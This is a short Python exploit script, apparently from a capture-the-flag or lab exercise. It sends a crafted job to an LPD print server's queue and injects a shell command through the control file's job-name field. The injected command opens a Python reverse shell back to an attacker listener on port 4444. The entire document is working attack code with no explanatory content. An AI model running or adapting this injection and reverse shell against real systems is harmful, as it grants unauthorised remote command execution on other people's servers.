#!/usr/bin/env python3

import socket

HOST = "10.129.248.117"
PORT = 1515
QUEUE = "archive_intake"

LHOST = "10.10.17.238"  # Replace with your tun0 IP
LPORT = 4444

job_name = (
    "test'; "
    f"python3 -c 'import os,socket,pty;"
    f"s=socket.socket();"
    f"s.connect((\"{LHOST}\",{LPORT}));"
    f"[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
    f"pty.spawn(\"/bin/bash\")'; "
    "#"
)

control_file = (
    "Hkali\n"
    "Pgautam\n"
    f"J{job_name}\n"
    "Ntest.txt\n"
).encode()

control_filename = "cfA001kali"

with socket.create_connection((HOST, PORT), timeout=10) as sock:
    print("[+] Connected to LPD server")

    # Start a print job for archive_intake.
    sock.sendall(b"\x02" + QUEUE.encode() + b"\n")

    # Tell the server the control-file size and name.
    header = (
        b"\x02"
        + str(len(control_file)).encode()
        + b" "
        + control_filename.encode()
        + b"\n"
    )

    sock.sendall(header)

    ack = sock.recv(1)
    print(f"[+] Header ACK: {ack.hex()}")

    # Send the vulnerable J field.
    sock.sendall(control_file + b"\x00")

    try:
        response = sock.recv(16)
        print(f"[+] Final response: {response.hex()}")
    except socket.timeout:
        print("[*] No final response; check the listener.")

print("[+] Payload submitted")

